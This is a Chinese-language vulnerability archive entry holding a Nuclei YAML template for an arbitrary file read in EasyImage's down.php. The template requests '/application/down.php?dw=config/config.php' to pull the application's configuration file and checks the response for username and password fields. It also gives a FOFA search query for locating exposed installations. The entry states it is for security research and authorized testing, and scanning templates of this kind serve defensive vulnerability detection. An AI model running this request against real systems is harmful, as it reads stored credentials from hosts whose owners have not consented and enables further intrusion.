---
title: 'easyimage-downphp-lfi: EasyImage down.php - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: EasyImage
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/easyimage-downphp-lfi.yaml
biupoc_url: https://poc.biu.life/ti/O1GlryyMw5xI2xInpSTekwon0KRyb1VflBf953AzJw1y-Ss-ajcHWvU7BY_998khSUU3ywoIemuPrFzStgtn7Wr8yJ5C7p7z6KO83UcAfUk
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/easyimage_downphp_lfi/
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://gitee.com/mangfu26/nuclei-templates/blob/main/README.md
- https://gitee.com/xqdd/nuclei-templates
---

# easyimage-downphp-lfi: EasyImage down.php - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/O1GlryyMw5xI2xInpSTekwon0KRyb1VflBf953AzJw1y-Ss-ajcHWvU7BY_998khSUU3ywoIemuPrFzStgtn7Wr8yJ5C7p7z6KO83UcAfUk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：EasyImage
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

down.php file in EasyImage is vulnerable to arbitrary file read.

## PoC

```yaml
id: easyimage-downphp-lfi

info:
  name: EasyImage down.php - Arbitrary File Read
  author: DhiyaneshDk
  severity: high
  description: down.php file in EasyImage is vulnerable to arbitrary file read.
  reference:
    - https://github.com/qingchenhh/qc_poc/blob/main/Goby/EasyImage_down.php_file_read.go
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="EasyImage-简单图床"
  tags: easyimage,lfi,exposure,config,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/application/down.php?dw=config/config.php"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "'user'=>"
          - "'password'=>"
          - "EasyImage"
        condition: and

      - type: word
        part: header
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 4a0a0047304502201a577495110cf318319453881479a2ba574f16bd77f90561c1f419065df3e8e102210088235f54def9959450fe06db133ffa541d33a7a3cb24f34f69781feb496cfb82:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_easyimage-downphp-lfi-easyimage-down-php-arbitrary-file-read.yaml`](../../pocs/2025/2025_easyimage-downphp-lfi-easyimage-down-php-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/easyimage-downphp-lfi.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/easyimage_downphp_lfi/
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://gitee.com/mangfu26/nuclei-templates/blob/main/README.md
- https://gitee.com/xqdd/nuclei-templates
